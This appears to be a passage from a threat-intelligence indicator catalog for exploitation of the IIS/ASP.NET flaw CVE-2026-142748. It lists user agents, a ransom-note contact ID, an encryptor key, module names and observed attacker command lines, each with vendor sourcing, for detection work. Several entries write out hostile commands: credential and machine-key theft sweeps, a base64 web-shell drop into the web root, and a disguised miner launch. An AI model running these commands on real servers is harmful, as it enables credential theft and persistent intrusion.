- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence low; Field Effect (IIS logs of one exploited server): browser user agent sent by both exploit sources, 23.166.88[.]6 and 38.114.120[.]119, about 50 minutes apart with different payloads; Field Effect says legitimate browsers also use it, so correlate with exploit request patterns, and reads the pair as consistent with shared exploit tooling rather than one operator.; first seen 2026-12-09T08:56Z; last seen 2026-12-09T09:47Z

### `Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6`

type: user_agent · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: c2; first-hand, confidence low; Rapid7 (beacon configuration and analysis): user agent the Cobalt Strike beacon of C-09 sends with its GET and POST requests to 38.33.137[.]165. An old Firefox 3.6 browser string, legitimate on its own (our note).

### `Mozilla/5.0 (compatible; NemesIIS-Audit/1.0)`

type: user_agent

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors; Update 10): pre-exploitation check that requests a random twelve-hexadecimal name with `.aspx`, then without the extension followed by a colon, then without the extension, to see how IIS and ASP.NET answer before exploiting.

### `Mozilla/5.0 (compatible; nemesiis-go/1.0)`

type: user_agent

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): the longer user agent Field Effect lists for the nemesiis-go tool.

### `NemesIIS-Key-Go/1.0`

type: user_agent

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: marker; first-hand, confidence medium; Rapid7 IOC list, under "User Agents" (added 2026-12-11; vantage not stated): Rapid7 does not say which requests or addresses sent it. A self-named NemesIIS tool, which may be shared or public (our note).

### `NemesIIS-Killworld-Go/1.0`

type: user_agent

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: marker; first-hand, confidence medium; Rapid7 IOC list, under "User Agents" (added 2026-12-11; vantage not stated): Rapid7 does not say which requests or addresses sent it. A self-named NemesIIS tool, which may be shared or public (our note).

### `NemesIIS-PoC`

type: user_agent

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: marker; first-hand, confidence medium; Rapid7 IOC list, under "User Agents" (added 2026-12-11; vantage not stated): Rapid7 does not say which requests or addresses sent it. A self-named NemesIIS tool, which may be shared or public (our note).; VARIANT: `<any>NemesIIS-PoC` (Field Effect: user agents ending in this string; the same marker at lower precision)

### `Nemesiis-cve-2026-142748-weaponized`

type: user_agent

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: marker; first-hand, confidence medium; Rapid7 IOC list, under "User Agents" (added 2026-12-11; vantage not stated): Rapid7 does not say which requests or addresses sent it. A self-named NemesIIS tool, which may be shared or public (our note).

### `curl/8.5.0`

type: user_agent · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence low; Acronis (endpoint telemetry): user agent of the Filebin script downloads (Field Effect reports the same `iwr -UserAgent 'curl/8.5.0'`). The genuine curl 8.5.0 user agent, legitimate on its own (our note); part of C-14, left untagged.

### `nemesiis-cve-2026-142748-c/1.0`

type: user_agent

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: marker; first-hand, confidence medium; Lupovis sensor network: user agent of the `GET /` checks that 154.201.91[.]13 sent to Confluence, Danfoss and F5 sensors on 11, 12 and 13 December; Lupovis calls the sender a NemesIIS checker. A self-named checker that may be a shared or public tool (our note).; first seen 2026-12-11; last seen 2026-12-13
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: marker; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: user agent of the requests from 154.201.91[.]13 that exploited the server at 07:02 UTC on 2026-12-11 and installed a GX bot implant.; first seen 2026-12-11T07:02Z
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): self-named exploitation or probing tool (Lupovis's NemesIIS checker user agent).

### `nemesiis-cve-2026-142748-poc`

type: user_agent

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): self-named exploitation or probing tool.

### `nemesiis-go`

type: user_agent

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; Updates 10 and 11): self-named exploitation tool that sent 8,215 of the 8,464 exploit requests the sensors received from 2026-12-10 to 2026-12-14, in runs of 208, 490 or 539 requests over 9 to 21 minutes, each from a fresh cloud address and marked with an `X-NemesIIS` token, against 51 WinSxS paths and the RD Web Access, Citrix, website root, OWA, WSUS and ActiveSync paths.

## tox_id

### `7584478F2ACF7AA64AFFAA5A6D486B83706F1602B2C2617A60287B1FB12E9A284B369A2AD0F4`

type: tox_id · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: contact; first-hand, confidence high; Huntress (sample analysis): qTox ID in the `README.md` ransom note, which tells victims to contact the operator through qTox, offers a test decryption and suggests a data recovery company if the operator cannot be reached.; first seen 2026-12-12
- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: contact; first-hand, confidence high; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): attacker contact in the `README.md` ransom note. The same ID Huntress recovered from its own sample in a different intrusion (see C-01).; first seen 2026-12-12

## crypto_key

### `IVgBsOqxV2cWI6VsH2DIFCaJPqvgqbuNDjx/5xCp00Y=`

type: crypto_key · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: crypto_material; first-hand, confidence high; Huntress (sample analysis): base64 AES-256 key hardcoded in `project.xml` that decrypts the encryptor DLL.; first seen 2026-12-12

## dotnet_module

### `FileEncryptor20`

type: dotnet_module · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: encryptor; first-hand, confidence medium; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): in-memory encryptor loaded by the MSBuild inline task; no ransomware executable is written to disk.; first seen 2026-12-12; last seen 2026-12-13; VARIANT: Huntress names the same encryptor `FileEncryptor20.dll`; different precision; match both; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: encryptor; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: r3nzsec's Defender saw `FileEncryptor20` in both `MSBuild.exe` processes; Lupovis says it is loaded in memory.; first seen 2026-12-12; VARIANT: Huntress names the same encryptor `FileEncryptor20.dll`; different precision; match both; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)

### `FileEncryptor20.dll`

type: dotnet_module · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: encryptor; first-hand, confidence medium; Huntress (sample analysis): .NET encryptor assembly built against the CLR 2.0 runtime string and loaded in memory by the MSBuild loader. Huntress says its leftovers (`TestMode`, a `C:\test\` root) point to an immature or hand-built tool.; first seen 2026-12-12; VARIANT: Unit 42 names the same encryptor module `FileEncryptor20` (no `.dll`); different precision; match both

### `single_any`

type: dotnet_module · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: loader; first-hand, confidence medium; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): .NET module of the in-memory loader that the injected code downloads and runs with `Assembly.Load`; the loader starts `MSBuild.exe` with a project file whose inline C# task loads the encryptor.; first seen 2026-12-12

## service_name

### `zc<digits>`

type: service_name · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): services named `zc` followed by 14 or more digits.

## command_line

### `"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" /nologo /v:q /nr:false /m:1 "C:\ProgramData\DeviceHealth_<10hex>\project.xml"`

type: command_line · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress (victim telemetry): 64-bit MSBuild launched as SYSTEM by the scheduled task, quiet and with no node reuse, followed by `csc.exe` (command file in a random folder under `C:\Windows\TEMP`) and `cvtres.exe`. Vendor spelling uses `[10 hex characters]`.; first seen 2026-12-12

### `"C:\Windows\System32\cmd.exe" /c <any> > C:\Windows\TEMP\o_<6alnum>.txt 2>&1`

type: command_line · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: loader; first-hand, confidence medium; Huntress (victim telemetry, seen across many endpoints but not all): command line of the two-request run-and-read-back loader started by `w3wp.exe`; a POST runs the command and a GET reads the output file back. Vendor spelling uses `[command]` and `o_[6 characters].txt`; Huntress's file-name regex is `o_[a-z0-9]{6}`.; VARIANT: Field Effect reports one instance, `cmd.exe /c set /a <digits>+<digits> > C:\Windows\TEMP\o_<6alnum>.txt 2>&1` (same output-file pattern, a specific command)

### `"cmd.exe" /c findstr /si /i /m "connectionString AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY machineKey EncryptionKey DecryptionKey DATABASE_URL" C:\inetpub\wwwroot\*`

type: command_line

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry): one of four `findstr` commands in a scripted sweep for credential keywords in the web root, the IIS configuration directory and `C:\ProgramData`.; VARIANT: Huntress's row spells the same command with an unquoted `cmd.exe`

### `"cmd.exe" /c findstr /si /i /m "password passwd pwd secret api_key apikey token" C:\inetpub\wwwroot\*`

type: command_line

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry): one of four `findstr` commands in a scripted sweep for credential keywords, which also requested cloud instance-metadata credentials with `curl.exe` (including an IMDSv2 token) whatever the hosting, listed scheduled tasks, queried the Winlogon registry key and dumped environment variables with encoded PowerShell.

### `"cmd.exe" /c findstr /si /i /m "password secret api" C:\ProgramData\*.config C:\ProgramData\*.json`

type: command_line

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry): one of four `findstr` commands in a scripted sweep for credential keywords, here configuration and JSON files in `C:\ProgramData`.

### `"cmd.exe" /c findstr /si /i /m "password userName machineKey connectionString" C:\Windows\System32\inetsrv\config\*`

type: command_line

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry): one of four `findstr` commands in a scripted sweep for credential keywords, here the IIS configuration directory.

### `%TEMP%\svchost.exe --bypass`

type: command_line · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; first-hand, confidence high; Field Effect (analysis of the retrieved script `x`, Variant D): `x` saves `nw.exe` as `svchost.exe` in the temporary directory and, if it is larger than 300,000 bytes, runs it in a hidden window with `--bypass`; the file also accepts `--nosb`. Field Effect says the file name, argument and pool match the Rust Stratum relay other researchers reported, so the two reports describe the same tool.; VARIANT: Huntress, and Field Effect relaying researchers, spell it `C:\Windows\Temp\svchost.exe --bypass` (the temporary directory of a service identity, our reading)

### `%windir%\syswow64\svchost.exe -k wksvc`

type: command_line · ⚠ Do not block · ⚠ pattern, not a literal value

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence low; Rapid7 beacon configuration (sample analysis): x86 `SpawnTo` process into which the C-09 beacon injects. A legitimate Windows binary and service-host argument. Rapid7's prose spells it with doubled backslashes.

### `C:\Windows\System32\cmd.exe /c (echo NEMESIIStzfn900&findstr /s /i /c:machineKey C:\WINDOWS\Microsoft.NET\Framework64\v4.0.30319\Config\*.config&echo NEMESIIStzfn901&findstr /s /i /c:machineKey C:\WINDOWS\Microsoft.NET\Framework\v4.0.30319\Config\*.config&echo NEMESIIStzfn902&whoami /user&echo NEMESIIStzfn903&reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s) > C:\WINDOWS\TEMP\o_yvsho6.txt 2>&1`

type: command_line

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence high; Rapid7 (telemetry from impacted customers): sample command line sent after the enumeration commands to collect ASP.NET machine keys: `findstr` for `machineKey` in the 64-bit and 32-bit .NET Framework `Config` folders, `whoami /user` and `reg query` of `AutoGenKeys`, between `NEMESIIStzfn900` to `NEMESIIStzfn903` markers. The output file was retrieved (Rapid7 does not say by whom) and held, per Rapid7, the account SID and the full `AutoGenKeyV4` machine key, which could be used for further exploitation or persistence; Rapid7 says the actors target machine keys to keep access after a patch.; VARIANT: Field Effect gives the same command as a pattern, `cmd.exe /c (echo NEMESIIS<any>00&findstr ...) > C:\Windows\TEMP\o_<any>.txt`, with quoted arguments and no `2>&1` (same command, other runs or tool versions)

### `C:\Windows\Temp\svchost.exe --bypass`

type: command_line · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: mining_pool; first-hand, confidence medium; Huntress (victim telemetry): command that runs the Rust-based local Stratum relay.; VARIANT: Field Effect's sample analysis gives `%TEMP%\svchost.exe --bypass` (the loader saves to the temporary directory of the running identity); SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: loader; relayed, confidence medium; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): Rust-based Stratum relay run from `C:\Windows\Temp\svchost.exe` alongside `nm-helper.exe` and mining to MoneroOcean. Field Effect says it found the same command in the Variant D payload.; VARIANT: Field Effect's own sample analysis gives `%TEMP%\svchost.exe --bypass`; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)

### `MSBuild.exe /nologo /v:q /nr:false /m:1 "C:\ProgramData\DeviceHealth_4fa56c1087\project.xml"`

type: command_line · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress SOC (victim telemetry): observed command line of MSBuild run as SYSTEM by task `D4fa56c1087`, with that task's `project.xml` as its only argument; followed by `csc.exe`, `cvtres.exe` and `schtasks.exe /Delete` for the same task.; first seen 2026-12-12

### `cmd /c echo NEMESIIS-RCE:88s49DGP-%USERNAME%&whoami`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (IIS logs and endpoint telemetry of one exploited server): command exploit source 38.114.120[.]119 sent at 2026-12-09T09:47Z to several WinSxS folder paths; the request for the installed .NET build returned HTTP 200 and ran it through the `WScript.Shell` object, which starts `cmd.exe` from `w3wp.exe`. Field Effect says the payload split its marker so the full string appears only in the command output, not in the request.; first seen 2026-12-09T09:47Z

### `cmd /c echo NEMESIIS-RCE:<any>-%USERNAME%&whoami`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry, Variant F): check whose marker names the vulnerability and carries an identifier and `%USERNAME%`, which resolves to the computer account name ending in `$`, so each response can be matched to its target. Vendor spelling `<identifier>`.; VARIANT: Rapid7 spells it `cmd /c echo NEMESIIS-RCE:<any>-<any>$&whoami`, with the host name and `$` where `%USERNAME%` stands (likely the same check after expansion, our reading)

### `cmd /c echo NEMESIIS-RCE:<any>-<any>$&whoami`

type: command_line · ⚠ pattern, not a literal value

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence medium; Rapid7 (telemetry from impacted customers): the second enumeration command seen at all impacted customers to confirm exploitation: a marker naming the vulnerability, a token, and the host name followed by `$` (the computer account). Vendor spelling `<token>-<HOST>$`.; VARIANT: Field Effect spells the check `cmd /c echo NEMESIIS-RCE:<any>-%USERNAME%&whoami`, whose variable resolves to the computer account name ending in `$` (likely the same check before and after expansion, our reading)

### `cmd /c echo NMT<digits>-<digits>-<digit> & whoami & hostname & ver`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry, Variant F): check with a numeric `NMT` marker followed by three discovery commands. Field Effect says the marker formats suggest several tools or operators working from the same exploit.

### `cmd /c echo artex-7421`

type: command_line

- [Microsoft](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/); first reported 2026-12-11; report date 2026-12-12; roles: marker; first-hand, confidence medium; Microsoft Threat Intelligence (investigation of one IIS server, "Server A"; telemetry type not stated): native execution probe that a command process ran about one second after `w3wp.exe` launched the compiler `vbc.exe` in CVE-2026-142748 exploitation. Microsoft says ARTEX, an agentic offensive framework, frequently writes its framework name and an intent number into the commands it runs, which Microsoft calls direct evidence of ARTEX involvement (Microsoft's attribution to the framework, not ours). Other commands may carry other numbers (our reading). Microsoft says threat actors use ARTEX, so a match shows the framework, not one operator.

### `cmd /c whoami&echo RCE:&set /a <digits>-1`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry, Variant A; near-identical tests at more than a dozen unrelated organisations on 2026-12-09): code-execution check started by `w3wp.exe` that prints a fixed label and subtracts 1 from a random eight-digit number that differs on every host, giving a scanner a value to match. Vendor spelling `<random number>`.; first seen 2026-12-09; VARIANT: Huntress lists the fragment `echo RCE:&set /a` (same check, less precise)
- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence medium; Rapid7 (telemetry from impacted customers): one of two enumeration commands Rapid7 says it saw at all impacted customers, run to confirm exploitation. Vendor spelling `<8 digits>`.; VARIANT: Huntress lists the fragment `echo RCE:&set /a` (same check, less precise)

### `cmd.exe /c (echo NEMESIIS<any>00&findstr /s /i /c:"machineKey" "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\*.config"&echo NEMESIIS<any>01&findstr /s /i /c:"machineKey" "C:\Windows\Microsoft.NET\Framework\v4.0.30319\Config\*.config"&echo NEMESIIS<any>02&whoami /user&echo NEMESIIS<any>03&reg query "HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys" /s) > C:\Windows\TEMP\o_<any>.txt`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence high; Field Effect (victim telemetry): single machine-key theft command that searches both .NET Framework `Config` folders for `machineKey` elements, gets the account SID and queries the auto-generated key location, with a numbered marker before each step so a script can split the output. Vendor spelling `NEMESIIS<id>` and `o_<random>.txt`.; VARIANT: Rapid7 gives one literal run, `C:\Windows\System32\cmd.exe /c (echo NEMESIIStzfn900&...) > C:\WINDOWS\TEMP\o_yvsho6.txt 2>&1`, with unquoted arguments and `2>&1` (same command, another run)

### `cmd.exe /c del %TEMP%\o 2>nul & del %TEMP%\e 2>nul & findstr /i "physicalPath" %windir%\system32\inetsrv\config\applicationHost.config >> %TEMP%\o 2>> %TEMP%\e & echo ENDNMSS >> %TEMP%\o`

type: command_line · clusters: [C-08](clusters/C-08-endnmss-webshell-toolset.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence high; Field Effect (victim telemetry): second of three steps of the web shell deployment attempts, each run through `w3wp.exe`; reads the web root's location from the IIS configuration into the `ENDNMSS` output format.

### `cmd.exe /c del %TEMP%\o 2>nul & del %TEMP%\e 2>nul & whoami >> %TEMP%\o 2>> %TEMP%\e & echo ENDNMSS >> %TEMP%\o`

type: command_line · clusters: [C-08](clusters/C-08-endnmss-webshell-toolset.md) (medium) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence high; Field Effect (victim telemetry, Variant F): check that clears the output files `%TEMP%\o` and `%TEMP%\e`, appends `whoami` output and ends with the fixed string `ENDNMSS`; Field Effect says the same files and marker open the web shell deployment attempts, which ties those attempts to this format.

### `cmd.exe /c echo HG<8hex> && whoami`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry, Variant B, 2026-12-09): code-execution check with a random marker of `HG` and eight hex characters; Field Effect says it may be a different tool, build or operator from Variant A. Vendor spelling `HG<eight hex characters>`.; first seen 2026-12-09

### `cmd.exe /c findstr /si /i /m "connectionString AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY machineKey EncryptionKey DecryptionKey DATABASE_URL" C:\inetpub\wwwroot\*`

type: command_line

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: other; first-hand, confidence medium; Huntress (victim telemetry, one incident in Update #1): search of the web root for cloud credentials, application secrets, machine keys and connection strings. Update #1 writes it with a quoted `"cmd.exe"`.; VARIANT: Field Effect spells the same command with a quoted `"cmd.exe"`, as Huntress's Update #1 does

### `cmd.exe /c set /a <digits>+<digits> > C:\Windows\TEMP\o_<6alnum>.txt 2>&1`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry, Variant F): arithmetic check written to an output file in `C:\Windows\TEMP`. Vendor spelling `<number>+<number>` and `o_<six random characters>.txt`.; VARIANT: Huntress's run-and-read-back loader `"C:\Windows\System32\cmd.exe" /c <any> > C:\Windows\TEMP\o_<6alnum>.txt 2>&1` (same output-file pattern, any command)

### `cmd.exe /c whoami > c:\windows\temp\KB<digits>.tmp`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (victim telemetry, Variant F): `whoami` written to a KB-numbered file in the Windows temporary directory.; VARIANT: Huntress spells it `whoami > C:\Windows\Temp\KB<digits>.tmp` (same check, without the `cmd.exe` prefix)

### `echo M<digits> & whoami & hostname & ver`

type: command_line · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence medium; Field Effect (IOC table, Variant F; victim telemetry): the same check with a marker of `M` and seven digits. Vendor spelling "echo M followed by seven digits".

### `echo RCE:&set /a`

type: command_line

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: other; first-hand, confidence medium; Huntress (victim telemetry): command fragment used to confirm remote code execution; Huntress also describes `set /a` arithmetic canaries (see detections).; VARIANT: Field Effect and Rapid7 give the full check `cmd /c whoami&echo RCE:&set /a <digits>-1` (same check, more precise)

### `findstr /s /i /c:machineKey C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\*.config`

type: command_line

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: other; first-hand, confidence medium; Rapid7 (telemetry from impacted customers): the `findstr` step of the machine-key collection command, listed on its own as a hunting value. The sample command spells the folder `C:\WINDOWS\...` and runs the same search on the 32-bit `Framework` folder.

### `net stop MSSQLSERVER`

type: command_line · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress (victim telemetry and sample analysis): SQL Server service stop run as SYSTEM by the encryptor so database files unlock; the payload analysis spells it `net.exe stop MSSQLSERVER`. A common administrative command on its own; part of the C-01 Sorry activity, left untagged because it is generic.; first seen 2026-12-12
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; relayed, confidence low; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: run before encryption to stop SQL Server; MySQL is stopped through `wmic` (command not given). A common administrative command; part of the C-01 Sorry activity, left untagged because it is generic.; first seen 2026-12-12; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)

### `powershell -nop -c (pwd).Path`

type: command_line · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: other; first-hand, confidence low; Field Effect (victim telemetry, Variant F): PowerShell started by `w3wp.exe` that returns the working directory. Legitimate on its own.

### `powershell.exe -NoProfile -NonInteractive -Command [IO.File]::WriteAllBytes('C:\inetpub\wwwroot\default_jsbg.ashx',[Convert]::FromBase64String('<any>'))`

type: command_line · ⚠ pattern, not a literal value

